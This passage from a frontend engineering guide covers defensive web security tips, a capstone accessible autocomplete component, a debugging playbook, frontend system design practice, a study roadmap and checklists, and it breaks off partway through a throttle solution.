- **Load it late** (`async`/`defer`, after user interaction, or behind a "facade": a static image of the chat widget that loads the real widget on click). This is a performance win as well ([topic 20](#20-core-web-vitals-measuring-what-users-feel)).
- **Keep it away from sensitive pages** (login, checkout, account settings) where possible.

SRI only works for files that don't change; a vendor script that updates itself under the same URL can't be pinned, which is itself a reason to prefer self-hosting or iframes.

### Storing auth tokens

| Storage | Readable by injected JS (XSS)? | Sent automatically (CSRF risk)? |
|---|---|---|
| `localStorage` / `sessionStorage` | ❌ Yes, XSS can steal it | ✅ No |
| `HttpOnly; Secure; SameSite` cookie | ✅ No, JS can't read it | Sent automatically, mitigated by `SameSite` |
| In memory (a JS variable) | Only while the page is open | ✅ No |

A common recommendation is an `HttpOnly`, `Secure`, `SameSite` cookie for the session, because XSS then can't read the token, although it can still act as the user while the page is open. **Preventing XSS remains the priority**; storage choices only limit the damage.

### Other essentials

- **Clickjacking:** another site loads yours in an invisible iframe to trick clicks. Prevent it with `frame-ancestors 'none'` in CSP (or `X-Frame-Options: DENY`).
- **Dependencies:** your `node_modules` is code you ship. Run `npm audit`, keep dependencies updated, and be cautious about adding packages for trivial tasks.
- **Secrets:** anything in frontend code is public, including environment variables bundled at build time. API keys with real privileges belong on the server.
- **`target="_blank"`:** modern browsers apply `rel="noopener"` by default; add it explicitly when supporting older ones.

### Pitfalls

- **Sanitizing on input instead of escaping on output.** Data is used in many contexts (HTML, attributes, URLs, JSON in a `<script>`); escape for the context where it's inserted, and let the framework do it.
- **Escaping HTML but not URLs.** React escapes text, but `<a href={userUrl}>` still runs `javascript:` URLs. Validate protocols (`safeHref`).
- **A CSP with `'unsafe-inline'`** (or a wildcard host) gives a false sense of security.
- **Trusting the client.** Hiding an admin button is UX; the server must check authorization on every request.
- **Secrets in environment variables** that the bundler inlines (`VITE_*`, `NEXT_PUBLIC_*` are public by design).
- **Logging tokens or personal data** to the console or error tracker ([topic 31](#31-observability-error-tracking-rum-and-source-maps)).
- **Outdated dependencies with known vulnerabilities**, and installing packages with typo-squatted names. Review new dependencies like code.

### When not to use it

Security isn't optional, but some measures are misapplied:
- **Don't rely on CORS as access control**; it governs what *browsers* may read, nothing else.
- **Don't roll your own sanitizer or crypto.** Use DOMPurify, the platform's `crypto.subtle`, and your framework's escaping.
- **Don't add a CSRF token to every request** if you use `SameSite` cookies and token-based (non-cookie) auth for your API; understand which attack your setup is actually exposed to.

### Practice

1. Build a comment box vulnerable to XSS, exploit it with an `<img onerror>` payload, then fix it three ways: `textContent`, escaping, DOMPurify.
2. Add a strict CSP in report-only mode to a small site, read the violation reports, fix them, then enforce it (including Trusted Types).
3. Explain, in your own words, why a CORS error can't be fixed in frontend code.

Stuck? See the [hints and solutions for this topic](#s42-frontend-security-essentials).

---

# Putting it together

---

## 43. Capstone: an accessible, fast autocomplete

This single component combines most of the guide: **debounce** (topic 1), **cancelation and race safety** (topic 4), **caching** (topic 5), **empty, error and loading states** (topic 9), **keyboard navigation, the ARIA combobox and live-region announcements** (topic 29), **safe HTML escaping** (topic 42) and **match highlighting**. The extensions below pull in most of the rest.

Save it as an `.html` file and open it in a browser. The fake API has random latency, so you can see that responses arriving out of order never show wrong results.

```html
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Autocomplete capstone</title>
<style>
  body { font: 16px system-ui, sans-serif; padding: 40px; }
  .ac { position: relative; width: 320px; }
  .ac input { width: 100%; padding: 8px; box-sizing: border-box; font: inherit; }
  .ac ul { position: absolute; left: 0; right: 0; margin: 4px 0 0; padding: 0; list-style: none;
           border: 1px solid #ccc; background: #fff; max-height: 240px; overflow-y: auto; }
  .ac li { padding: 6px 8px; cursor: pointer; }
  .ac li[aria-selected="true"] { background: #dbeafe; }
  .ac mark { background: none; font-weight: 700; }
  .visually-hidden { position: absolute; width: 1px; height: 1px; padding: 0; margin: -1px;
                     overflow: hidden; clip-path: inset(50%); white-space: nowrap; border: 0; }
</style>
</head>
<body>
<div class="ac">
  <label for="country">Country</label>
  <input id="country" type="text" role="combobox" autocomplete="off"
         aria-autocomplete="list" aria-expanded="false" aria-controls="country-list">
  <ul id="country-list" role="listbox" aria-label="Countries" hidden></ul>
  <div id="search-status" role="status" class="visually-hidden"></div>
</div>

<script>
const COUNTRIES = ['Argentina', 'Australia', 'Austria', 'Belgium', 'Brazil', 'Canada', 'Chile',
  'China', 'Denmark', 'Egypt', 'Finland', 'France', 'Germany', 'Greece', 'India', 'Indonesia',
  'Ireland', 'Italy', 'Japan', 'Kenya', 'Mexico', 'Netherlands', 'New Zealand', 'Nigeria',
  'Norway', 'Peru', 'Poland', 'Portugal', 'Singapore', 'South Africa', 'Spain', 'Sweden',
  'Switzerland', 'Thailand', 'Turkey', 'United Kingdom', 'United States', 'Vietnam'];

// Fake API with random latency (100–700 ms) so responses can arrive out of order
function fakeSearch(query, { signal }) {
  return new Promise((resolve, reject) => {
    const timer = setTimeout(() => {
      const q = query.toLowerCase();
      resolve(COUNTRIES.filter(c => c.toLowerCase().includes(q)));
    }, 100 + Math.random() * 600);
    signal.addEventListener('abort', () => {
      clearTimeout(timer);
      reject(new DOMException('Aborted', 'AbortError'));
    }, { once: true });
  });
}

function debounce(fn, wait) {
  let timer;
  return (...args) => { clearTimeout(timer); timer = setTimeout(() => fn(...args), wait); };
}

const input = document.getElementById('country');
const list = document.getElementById('country-list');
const statusEl = document.getElementById('search-status');
const cache = new Map();   // query → results
let controller = null;
let results = [];
let active = -1;           // index of the highlighted option, -1 = none

function escapeHTML(s) {
  return s.replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
}

function highlight(text, query) {
  const i = text.toLowerCase().indexOf(query.toLowerCase());
  if (!query || i === -1) return escapeHTML(text);
  return escapeHTML(text.slice(0, i))
    + '<mark>' + escapeHTML(text.slice(i, i + query.length)) + '</mark>'
    + escapeHTML(text.slice(i + query.length));
}

function render() {
  const query = input.value.trim();
  list.innerHTML = results.map((r, i) =>
    `<li id="opt-${i}" role="option" aria-selected="${i === active}">${highlight(r, query)}</li>`
  ).join('');

  const open = results.length > 0;
  list.hidden = !open;
  input.setAttribute('aria-expanded', String(open));

  if (active >= 0) {
    input.setAttribute('aria-activedescendant', `opt-${active}`);
    document.getElementById(`opt-${active}`).scrollIntoView({ block: 'nearest' });
  } else {
    input.removeAttribute('aria-activedescendant');
  }
}

function closeList() {
  results = [];
  active = -1;
  render();
}

function showResults(query, data) {
  if (query !== input.value.trim()) return;   // belt and braces: ignore anything stale
  if (document.activeElement !== input) return;   // the user has left the field: don't pop the list open
  results = data;
  active = -1;
  render();
  statusEl.textContent = data.length
    ? `${data.length} result${data.length === 1 ? '' : 's'} available. Use up and down arrows to choose.`
    : 'No results';
}

async function search(query) {
  controller?.abort();                                                  // topic 4: cancel whatever is in flight
  if (!query) { closeList(); statusEl.textContent = ''; return; }
  if (cache.has(query)) return showResults(query, cache.get(query));   // topic 5: cache

  controller = new AbortController();
  try {
    const data = await fakeSearch(query, { signal: controller.signal });
    cache.set(query, data);
    showResults(query, data);
  } catch (err) {
    if (err.name !== 'AbortError') statusEl.textContent = 'Search failed. Please try again.';
  }
}

function choose(index) {
  input.value = results[index];
  closeList();
  statusEl.textContent = `${input.value} selected`;
}

const debouncedSearch = debounce(search, 250);                          // topic 1: debounce
input.addEventListener('input', () => debouncedSearch(input.value.trim()));

input.addEventListener('keydown', (e) => {                              // topic 29: keyboard
  if (list.hidden) return;
  if (e.key === 'ArrowDown') {
    e.preventDefault();
    active = (active + 1) % results.length;
    render();
  } else if (e.key === 'ArrowUp') {
    e.preventDefault();
    active = (active - 1 + results.length) % results.length;
    render();
  } else if (e.key === 'Enter' && active >= 0) {
    e.preventDefault();
    choose(active);
  } else if (e.key === 'Escape') {
    closeList();
  }
});

// mousedown (not click) fires BEFORE the input's blur, so the option is chosen before the list closes
list.addEventListener('mousedown', (e) => {
  const option = e.target.closest('li');
  if (!option) return;
  e.preventDefault();
  choose(Number(option.id.slice('opt-'.length)));
});

// Leaving the field: stop the pending request and close. Without the abort (and the focus check in
// showResults), a slow response would reopen the list after the user had already tabbed away.
input.addEventListener('blur', () => { controller?.abort(); closeList(); });
</script>
</body>
</html>
```

### Things to try with it

1. Type "an" quickly and watch the Console: open DevTools and add a `console.log` in `fakeSearch` to see requests being canceled.
2. Remove `controller?.abort()` and the stale check in `showResults`, then type fast. You'll eventually see results that don't match the input: the race condition from topic 4.
3. Turn on a screen reader and use it with only the keyboard.
4. Type `<b>` to confirm the escaping works: it should appear as literal text, not bold.
5. Type "an" and press `Tab` immediately, before the results arrive. The list must stay closed. Then remove the `blur` abort and the focus check in `showResults` and try again: the list opens on a field you've left, a bug you'll find in many real autocompletes.

**What it deliberately leaves out.** This is a teaching version, not a library. A production combobox also opens with `ArrowDown` from a closed list, shows a visible loading and "no results" state (here they are only announced), handles touch and IME composition, and positions the popup so it isn't clipped. The [WAI-ARIA combobox pattern](#48-resources) lists the full expected behavior; the extensions below cover most of the rest.

### Extensions (in rough order of difficulty)

1. Show a loading indicator only if the request takes longer than 300 ms, and keep it for at least 500 ms (`withLoadingIndicator` from [topic 9](#9-loading-empty-and-error-states)).
2. Keep the query in the URL (`?q=`, with `replaceState` while typing) so searches survive refresh and can be shared ([topic 14](#14-url-as-state-deep-links-filters-and-scroll-restoration)).
3. Add a "Recent searches" section from `localStorage` when the input is empty, using the safe storage wrapper ([topic 27](#27-browser-storage-and-cross-tab-sync)).
4. Swap the fake API for a real public API, with timeouts, retry ([topic 6](#6-retry-backoff-timeouts-and-rate-limits)) and an error state with "Retry".
5. Write tests: fake timers for the debounce, controllable promises for the race, and a role-based Testing Library test plus an axe check ([topic 30](#30-testing-frontend-patterns)).
6. Make the results list virtualized ([topic 11](#11-virtual-scrolling-windowing)) and test with 50,000 items.
7. Use the trie ([topic 37](#37-trie-fast-prefix-search)) for local, offline suggestions, with accent-insensitive matching via `Intl.Collator` ([topic 40](#40-internationalization-and-localization)).
8. Prefetch the detail page of the highlighted option on `Enter` intent, and report search latency and zero-result queries to your RUM endpoint ([topics 22](#22-prefetching-on-intent-and-perceived-speed) and 31).
9. Rebuild it as a React component with `useDebouncedValue` and the `useSearch` hook from topic 4, then turn it into a `mod+k` command palette ([topic 38](#38-keyboard-shortcuts-and-command-palettes)).

---

## 44. Debugging playbook: symptoms, tools and common production bugs

Patterns are only half of the job. The other half is **diagnosis**: a user says "search is weird" or "the page gets slow after a while", and you need to find out which problem shape you're looking at. This section maps symptoms to causes, tools and fixes, and lists the production bugs you are most likely to meet.

### The debugging method

The same five steps work for every frontend bug (and match the debugging method in [04-javascript-modern-syntax.md](./04-javascript-modern-syntax.md#debugging-a-method-not-a-talent)):

1. **Reproduce it reliably.** Use the conditions users have: DevTools network throttling ("Slow 4G"), CPU throttling (4×–6×), an empty cache, a small viewport, the keyboard only, a different locale. Many "random" bugs are timing bugs that only appear under throttling.
2. **Name the problem shape** ([How seniors choose](#how-seniors-choose-between-options) and [Problem shapes](#problem-shapes-the-mental-model-behind-every-topic)). Out-of-order async? Main thread blocked? Something never cleaned up?
3. **Measure before changing anything.** A Performance trace, a heap snapshot, the Network waterfall. Guessing wastes days.
4. **Change one thing, measure again.**
5. **Lock it in with a test** ([topic 30](#30-testing-frontend-patterns)) so it can't come back, and add monitoring if it could recur in production ([topic 31](#31-observability-error-tracking-rum-and-source-maps)).

### Symptom → cause → tool

| Symptom | Likely causes | Where to look | Topics |
|---|---|---|---|
| Search shows results for an old query | Out-of-order responses | Network panel with throttling; log request IDs | 4 |
| Requests fire on every keystroke / scroll | Missing or recreated debounce/throttle | Network panel request count; check the function is created once | 1, 2 |
| The same request is sent several times | No deduplication; StrictMode double effects (dev only); effect dependencies changing every render | Network panel "Initiator" column; React DevTools "why did this render" | 5, 4 |
| Typing or clicking feels laggy | Long tasks; heavy re-renders; huge DOM | Performance panel: long tasks (red corners), "Interactions" track, React Profiler | 18, 11, 20 |
| Scrolling stutters | Layout thrashing in scroll handlers; non-passive listeners; expensive paints | Performance panel: purple Layout blocks with warnings; Rendering → Paint flashing | 16, 19, 17 |
| Content jumps while loading | Images without dimensions; late-inserted banners; font swaps; skeletons of the wrong size | Performance panel "Layout shifts" track; Lighthouse CLS audit | 20, 9 |
| Page slow to show anything | Big bundles; render-blocking resources; late-discovered hero image; slow server | Network waterfall; Lighthouse; bundle treemap | 15, 21, 23 |
| Memory grows; tab slows down over hours | Listeners, timers, subscriptions not cleaned up; detached DOM; unbounded caches | Memory panel heap snapshots (Comparison), Performance monitor | 24 |
| Blank page after a deploy for some users | Old tabs requesting deleted chunks; service worker serving old code | Console errors (failed dynamic import); Application → Service workers | 15, 28 |
| "Works for me" but not for a user | Browser support; extensions; locale/time zone; slow device; stale cache | Error tracker context; test in other engines; emulate locale and time zone in DevTools Sensors | 41, 40, 31 |
| Back button loses filters or scroll | State kept only in memory; scroll restored before data | URL bar; `history.state` in the console | 14 |
| Keyboard users get stuck or lost | Focus not managed; custom widgets without key handling | Tab through it; Accessibility tree in Elements panel | 29 |
| Stuff happens twice in development only | React StrictMode verifying cleanup | Check effect cleanups; it's a feature, not a bug | 4, 24 |
| Tabs disagree (logged out in one only) | No cross-tab sync | Two windows side by side | 27 |
| Upload stuck at 99% | Progress counts bytes sent, not server processing; server timeout | Network panel timing; server logs | 36 |

### DevTools you should know cold

- **Network**: throttling, "Disable cache", the Initiator column (which code started this request?), filtering by type, "Block request URL" to simulate failures, and the waterfall for request chains.
- **Performance**: record an interaction, look at the main thread flame chart, long tasks, the Interactions and Layout shifts tracks, and click a forced-reflow warning to jump to the line of code. Use CPU throttling.
- **Memory**: heap snapshots and their Comparison view, the "Detached" filter, Retainers, allocation timelines.
- **Performance monitor**: live JS heap size, DOM node count, event listener count, layouts per second.
- **Rendering**: Paint flashing, Layout shift regions, emulating `prefers-reduced-motion` and `prefers-color-scheme`.
- **Application**: storage (localStorage, IndexedDB, Cache Storage), service workers (update, unregister, bypass for network), Speculative loads, storage quota.
- **Elements → Accessibility**: the accessibility tree, computed names and roles.
- **Sources**: breakpoints, including **XHR/fetch breakpoints**, **event listener breakpoints** (break on every `keydown`), **DOM change breakpoints** (break when this node is modified), and conditional breakpoints and logpoints instead of `console.log` edits.
- **React DevTools**: the component tree with props and state, and the Profiler with "why did this render?".

### Common production bugs, and the habit that prevents each

| Bug | Habit that prevents it |
|---|---|
| Wrong results after fast typing | Every request that depends on changing input gets cancelation or a "latest wins" check |
| Infinite spinner | Every request has a timeout and an error state; every `loading = true` has a `finally` |
| Double charge / double submit | Disable while pending; idempotency keys for retries |
| Empty state shown during loading | Model state as one `status`, not booleans |
| Lost form input after an error | Never clear inputs on failure |
| App broken after deploy | `no-cache` HTML, chunk-error recovery, versioned service worker |
| Memory leak in a long session | Every setup returns a teardown; one `AbortController` per widget |
| Layout shift from images and ads | Reserve space: `width`/`height`, `aspect-ratio`, sized skeletons |
| XSS from "just this one `innerHTML`" | No raw HTML sinks without sanitization; Trusted Types in CSP |
| Time zone off-by-one dates | Store UTC instants, format with `Intl` in the user's zone |
| Feature works only in Chrome | Feature detection, a support policy, tests in all three engines |
| Data leak between users on a shared device | Clear storage and caches on logout; `private`/`no-store` for personal responses |

Use this section as a checklist when you review code, including your own.

---

## 45. Frontend system design

### What it is

Senior interviews (and real design reviews) ask: "Design the frontend for a news feed / autocomplete / chat app." There's no single right answer. The interviewer wants to see **structured thinking, sensible trade-offs, and awareness of the patterns in this guide.**

### The RADIO framework

A common structure for answering:

| Step | Questions to cover |
|---|---|
| **R**equirements | Who uses it, on what devices? Core features vs nice-to-haves? Scale (items, users, update frequency)? Offline? Accessibility and internationalization? |
| **A**rchitecture | Main components and how they relate. Rendering strategy (client-side, SSR, static). Where state lives (server cache vs client state). |
| **D**ata model | What entities exist and their shape. What's cached, normalized, or derived on the client. |
| **I**nterface (API) | Endpoints and their parameters, pagination style, real-time channel, error formats. Component props for a component-level question. |
| **O**ptimizations | Performance (virtualization, lazy loading, caching, prefetching, bundle budgets), network (debounce, dedup, batching, retries), UI states (loading, empty, error), accessibility, i18n, security, testing and observability. |

### Choosing a rendering strategy

The "Architecture" step almost always includes this decision. Know the options and their trade-offs (details in [06-react-guide.md §4.8](./06-react-guide.md#48-react-server-components-and-server-functions) and [§4.9](./06-react-guide.md#49-streaming-ssr-and-hydration)):

| Strategy | HTML is produced | Strengths | Weaknesses | Good for |
|---|---|---|---|---|
| **CSR** (client-side rendering, SPA) | In the browser, after JS loads | Simple hosting; rich interactivity; cheap servers | Slow first paint on weak devices; SEO needs care; big bundles | Dashboards and tools behind a login |
| **SSR** (server-side rendering) | On the server, per request | Fast first paint; SEO; fresh data | Server cost; hydration cost; time to first byte depends on data | Personalized pages that must be indexable or fast |
| **SSG** (static generation) | At build time | Fastest, cheapest (CDN); very robust | Rebuilds for changes; not per-user | Docs, blogs, marketing pages |
| **ISR / revalidation** | At build time, refreshed periodically or on demand | SSG speed with fresher data | Brief staleness; framework-specific | Product catalogs, content sites |
| **Streaming SSR + Server Components** | On the server, streamed in chunks as data arrives | Shell appears immediately; less client JS; data fetched next to the server | Framework complexity; new mental model | Large apps mixing static and dynamic parts |
| **Islands / partial hydration** | Static HTML with small interactive "islands" | Very little JS | Cross-island state is harder | Content-heavy sites with some interactivity |

Most real products mix them: a static marketing site, an SSR product page, a CSR dashboard. Say which part uses which, and why.

### Deciding where each piece of state lives

The second decision in every design is where state lives. Most "state management" pain comes from putting state in the wrong place: server data copied into a client store and going stale, filters in memory that vanish on refresh, a global store holding what one component needs. Ask these questions in order and stop at the first "yes":

| Question | Then it lives in | Why | Topics |
|---|---|---|---|
| Does the server own it (it's fetched, and other users or devices can change it)? | A **server cache** keyed by request (TanStack Query, a framework loader). Never copy it into your own store | It needs freshness, deduplication, invalidation and retries, not `setState` | 5, 26 |
| Should a link, a refresh or the Back button reproduce it? | The **URL** | Shareable, survives reload, one source of truth | 14 |
| Must it survive a reload or be shared across tabs, but isn't worth a server round trip? | **Browser storage** (with versioning and a fallback) | Preferences, drafts, recently viewed | 27 |
| Can it be calculated from other state or props? | **Nowhere**: derive it during render | Stored copies drift out of sync | 3 |
| Does only one component (or one subtree) use it? | **Local state**, lifted only as high as the nearest common parent | Easy to delete, impossible to misuse from elsewhere | 9, 32 |
| Do distant parts of the app read and change it (theme, signed-in user, a cart)? | **Shared client state**: context for values that rarely change, a small store (Zustand, Redux Toolkit) for ones that change often | Explicit, inspectable, and the only case that needs a "state library" | 8 |

Two rules of thumb fall out of the table. First, after server data moves into a server cache and filters move into the URL, the truly global client state in most apps is tiny. Second, when the same fact exists in two places, one of them is a cache of the other, and you must be able to say which one is the source of truth and how the copy is refreshed. [06-react-guide.md §3.13](./06-react-guide.md#313-state-management-landscape) covers the React tools for each row.

### How to make trade-offs sound senior

- **State the options, pick one, say what you give up.** "Cursor pagination, because the feed changes constantly; we lose jump-to-page, which this UI doesn't need."
- **Tie every optimization to a requirement.** Don't list virtualization unless the requirements say "thousands of items".
- **Talk about failure.** Slow network, offline, errors, partial data, a server returning 429, a deploy mid-session. Juniors design the happy path; seniors design the failure paths.
- **Mention accessibility, i18n, security and observability unprompted**, briefly. They're the difference between a demo and a product.
- **Draw the data flow**: where each piece of state lives (URL, server cache, client state, storage), and how it gets there.

### Worked example: design an autocomplete

**Requirements**
- Suggestions while typing; keyboard and mouse selection; works on mobile.
- Results within ~100 ms of a typing pause; handles slow networks gracefully.
- Accessible to screen reader and keyboard users.
- Out of scope: ranking algorithm (a server concern).

**Architecture**
- Components: `Autocomplete` (owns the state) → `Input` + `ResultsList` → `ResultItem`.
- Client state: the query, highlighted index, open/closed. Server state: results, held in a cache keyed by query.

**Data model**
```ts
type Suggestion = { id: string; label: string; type: 'product' | 'category' };
type CacheEntry = { results: Suggestion[]; fetchedAt: number };
// cache: Map<query, CacheEntry>, with an LRU limit of ~100 queries
```

**Interface**
```text
GET /api/suggest?q=<query>&limit=10
→ 200 { results: Suggestion[] }
```
Component props: `fetchSuggestions(query, signal)`, `onSelect(suggestion)`, `minChars`, `debounceMs`, `renderItem`.

**Optimizations**
- **Network:** debounce 200–300 ms; minimum 2 characters; cancel stale requests with `AbortController`; LRU cache; optionally prefetch popular queries.
- **Correctness:** "latest wins" so responses arriving out of order never show; handle empty and error states.
- **Rendering:** cap results at 10 (or virtualize a long list); highlight matches safely without `innerHTML` of raw data.
- **Accessibility:** ARIA combobox, `aria-activedescendant`, live region for result counts, visible focus.
- **UX:** loading indicator only after a delay to avoid flicker; preserve the typed text on errors; close on Escape and on outside click.
- **State:** query in the URL with `replaceState` so results are shareable; recent searches in `localStorage`.
- **Internationalization:** accent- and case-insensitive matching; localized result counts.
- **Testing:** fake timers for debounce, out-of-order response tests, role-based component tests.
- **Observability:** log search latency (p75, p95) and zero-result queries; error tracking with release tags.

### Practice questions

Work through each with RADIO, on paper, in 30–45 minutes:

1. An autocomplete (above), then compare your answer with the capstone code.
2. An infinite news feed with likes and comments.
3. A chat application (real-time, unread counts, message history, offline sending).
4. An image gallery with upload and a lightbox.
5. An e-commerce product page (variants, cart, reviews, performance).
6. A kanban board with drag and drop and multiple users.
7. A collaborative text editor (lite).
8. A data table with 100,000 rows: sort, filter, select, export.
9. A multi-step checkout form with validation, saved progress and payment (no optimistic UI here: why?).
10. A notifications center shared across tabs, with real-time updates and unread counts.
11. A command palette for a large web app (fuzzy search, shortcuts, recent commands).
12. An internationalized marketing site in 20 languages with a CMS (rendering strategy, locale routing, bundle size).

---

## 46. 12-week roadmap

Plan on 6–10 hours a week. Each week ends with something **built**, not just read. Topic numbers are in brackets.

| Week | Topics | Build |
|---|---|---|
| 1 | Debounce, throttle, memoization (1–3) | Both utilities with all options, tested with fake timers ([topic 30](#30-testing-frontend-patterns)); memoized expensive filter; LRU cache |
| 2 | Race conditions, caching, retries, concurrency (4–7) | Search box with cancelation, caching, retry and `Retry-After`; promise pool with progress |
| 3 | Event emitter, UI states, forms (8–10) | Toast system on an emitter; a widget with all seven UI states; a sign-up form with blur/input validation and an async username check |
| 4 | Virtual scrolling, infinite scroll, pagination, URL state, lazy loading (11–15) | Virtual list of 100,000 rows; infinite feed with cursor pagination and scroll restoration; filters in the URL; route-based code splitting |
| 5 | Accessibility, testing (29, 30) | Accessible modal, tabs and roving-tabindex toolbar; keyboard-only audit; tests for everything from weeks 1–4 |
| 6 | Rendering pipeline, observers, main thread, CSS (16–19) | Find and fix layout thrashing; replace scroll handlers with observers; move a heavy filter into a Web Worker |
| 7 | Core Web Vitals, loading, prefetching, bundle size (20–23) | Measure a real project with `web-vitals`; fix its worst metric; add intent prefetching; set a bundle budget in CI |
| 8 | Memory leaks, observability (24, 31) | Find and fix a leak with heap snapshots; add error reporting with breadcrumbs, hidden source maps and a custom RUM timing |
| 9 | Real-time, optimistic updates, storage, offline (25–28) | SSE dashboard or WebSocket chat; optimistic todo list; cross-tab logout; offline-capable notes app with IndexedDB |
| 10 | State machines, undo/redo, drag and drop, animation (32–35) | Kanban board with drag and drop, undo, FLIP animations and keyboard alternatives |
| 11 | Uploads, trie, shortcuts, batching, i18n, progressive enhancement (36–41) | Image uploader with progress; command palette (`mod+k`) on a trie; a DataLoader-style batcher; a two-language app with plurals and RTL |
| 12 | Security, capstone, debugging, system design (42–45) | Strict CSP with Trusted Types; capstone autocomplete plus all extensions; RADIO designs for 3 practice questions |

> **Mentor tip:** if a week overflows, skip ahead rather than stall. Tier 1 topics come up again in later weeks, so you'll revisit them naturally. After the 12 weeks, repeat the checklist below from memory: whatever you can't rebuild is your next week's plan.

---

## 47. Practice checklist

Tick these off as you build them **from scratch, without looking at the code above**. Being able to rebuild them from memory is the real test.

**Utilities**
- [ ] `debounce` with `leading`, `trailing`, `maxWait`, `cancel`, `flush`
- [ ] `throttle` with a trailing call, and `rafThrottle`
- [ ] `memoize` with a max size, `memoizeByObject` with a `WeakMap`, and `memoizeAsync` that doesn't cache errors
- [ ] `LRUCache` (with `Map`, then with a hash map plus doubly linked list)
- [ ] `retry` with exponential backoff, jitter, `shouldRetry` and `Retry-After`
- [ ] `promisePool` with a concurrency limit, settle mode and progress
- [ ] `Emitter` with `on`, `off`, `once`, `emit`
- [ ] A cache with deduplication and stale-while-revalidate, plus a `useSyncExternalStore` hook
- [ ] `createBatcher` (DataLoader pattern)
- [ ] `createUrlState` with `pushState`/`replaceState`/`popstate`
- [ ] A safe storage wrapper and a small IndexedDB helper
- [ ] A shortcut manager with scopes
- [ ] `Trie` with prefix search
- [ ] `createHistory` with undo and redo
- [ ] `flip()` for animating layout changes

**Components**
- [ ] Search box: debounce + cancelation + cache + loading, empty and error states
- [ ] A form with blur-then-input validation, an async check, and an error summary
- [ ] Virtual list: fixed height, then variable height
- [ ] Infinite scroll feed with `IntersectionObserver`, cursor pagination and scroll restoration
- [ ] Accessible modal (with `<dialog>`, then without)
- [ ] Accessible tabs with roving tabindex
- [ ] Draggable sortable list with a keyboard alternative and FLIP animation
- [ ] File uploader with preview, validation, progress and cancel
- [ ] Command palette
- [ ] Capstone autocomplete with all extensions

**Performance, memory and production skills**
- [ ] Record a Performance trace and identify a long task and a forced reflow
- [ ] Measure LCP, INP and CLS on a real page and improve one
- [ ] Move a heavy computation into a Web Worker
- [ ] Explain the HTTP caching headers on a real site's responses
- [ ] Read a bundle treemap and enforce a budget in CI
- [ ] Find a memory leak with heap snapshots and follow its retainers
- [ ] Set up error reporting with hidden source maps
- [ ] Write fake-timer tests, an out-of-order response test and a Playwright test

**Concepts you can explain to someone else**
- [ ] Debounce vs throttle vs `useDeferredValue`, with an example of each
- [ ] Why debounce doesn't fix race conditions
- [ ] The seven UI states and why `status` beats booleans
- [ ] How virtual scrolling fakes the scrollbar
- [ ] Offset vs cursor pagination, and the duplicate bug
- [ ] What belongs in the URL, and `pushState` vs `replaceState`
- [ ] The rendering pipeline and why `transform` animates cheaply
- [ ] Polling vs SSE vs WebSockets, and when to use each
- [ ] Which browser storage to use for what, and why tokens don't belong in `localStorage`
- [ ] REST vs GraphQL from the client's point of view
- [ ] Feature detection vs polyfills vs transpilation
- [ ] XSS, CSRF and CORS: what each is and isn't
- [ ] CSR vs SSR vs SSG vs streaming, and when to use each

---

## 48. Resources

| Resource | Use it for |
|---|---|
| **MDN Web Docs** (developer.mozilla.org) | The reference for every browser API in this guide, with compatibility tables |
| **web.dev** | Performance, Core Web Vitals, loading and rendering articles from the Chrome team |
| **javascript.info** | Deep explanations of closures, the event loop, promises |
| **patterns.dev** | Rendering, performance and design patterns, free |
| **WAI-ARIA Authoring Practices Guide** (w3.org/WAI/ARIA/apg) | Exact keyboard and ARIA behavior for every widget type, with examples |
| **GreatFrontEnd** and **BigFrontEnd.dev (BFE.dev)** | Machine-coding questions and frontend system design practice |
| **Chrome DevTools documentation** | Profiling, the Performance panel, network throttling |
| ***High Performance Browser Networking*** by Ilya Grigorik (free online) | How HTTP, TLS, WebSockets and mobile networks really work |
| **OWASP Cheat Sheet Series** | XSS, CSRF and other security defenses |
| **web.dev/baseline** and **caniuse.com** | Checking browser support before you rely on a feature |
| **Testing Library docs** and **Playwright docs** | Testing user behavior, by role, in jsdom and real browsers |
| **MSW (mswjs.io)** | Mocking the network for tests and local development |
| **Chrome DevTools: "Fix memory problems"** | Heap snapshots, detached nodes, allocation timelines |
| **FormatJS / ICU MessageFormat docs** | Plurals, selects and message formatting for i18n |
| **Sentry (or similar) docs on source maps** | How error trackers de-minify stack traces |
| **Library source code**: lodash (`debounce`, `throttle`), TanStack Virtual, TanStack Query, dnd-kit, DataLoader | Production-grade handling of the edge cases you'll miss at first |

> **Final mentor tip:** the goal isn't to memorize 42 patterns. It's to recognize the **problem shapes** behind them ([Problem shapes](#problem-shapes-the-mental-model-behind-every-topic)): "too many calls", "out-of-order async", "same work twice", "too much to render", "main thread blocked", "state in the wrong place", "things that never get cleaned up". Once you see the shape, you'll know which tool to reach for, even for problems this guide never mentions. And whatever you build, ask the senior questions: what does the user feel, what happens when it fails, and how will I know?

---

## 49. Solutions and hints

How to use this section: attempt the exercise first. When stuck for 20 minutes or more, read only the **hint**. Read the **solution** after you have something working, and compare: the differences are where the learning is. Solutions show one good answer, not the only one.

### S1. Debounce

1. **Hint:** wrap your fake `search` in a function that increments a counter and logs it. Type "how do I center a div" (21 characters). Without debounce you'll see about 21 requests; with a 300 ms debounce, usually 1–4 (one per pause). That ratio is the whole argument for debouncing.
2. **Hint:** `leading: true, trailing: false` is what you want for a button: the first click runs immediately, and further clicks within `wait` only restart the timer. Test it by double-clicking quickly: one save.
3. **Solution sketch:**

```js
const saveDraft = debounce((text) => localStorage.setItem('draft', text), 1000);
textarea.addEventListener('input', () => saveDraft(textarea.value));
window.addEventListener('pagehide', () => saveDraft.flush());   // run the pending save NOW
```

`pagehide` fires reliably when the tab is closed or navigated away, including on mobile, where `beforeunload` often doesn't. For server saves on `pagehide`, use `navigator.sendBeacon` or `fetch(url, { keepalive: true })`, because normal requests may be canceled as the page unloads.

### S2. Throttle

1. **Hint:** a raw scroll handler typically logs dozens of calls per second of scrolling; a 200 ms throttle logs about 5 per second, plus one final trailing call.
2. **Hint:** progress = `scrollY / (document.documentElement.scrollHeight - innerHeight)`. Set it as `transform: scaleX(progress)` on a fixed bar with `transform-origin: left` (compositor-only, [topic 19](#19-css-performance)).
3. **Solution:**

```js
function throttle(fn, wait, { leading = true, trailing = true } = {}) {
  let timer = null, last = 0, lastArgs = null, lastThis = null;

  function invoke() {
    last = Date.now();
    const args = lastArgs, ctx = lastThis;
    lastArgs = lastThis = null;
    fn.apply(ctx, args);
  }

  function throttled(...args) {
    const now = Date.now();
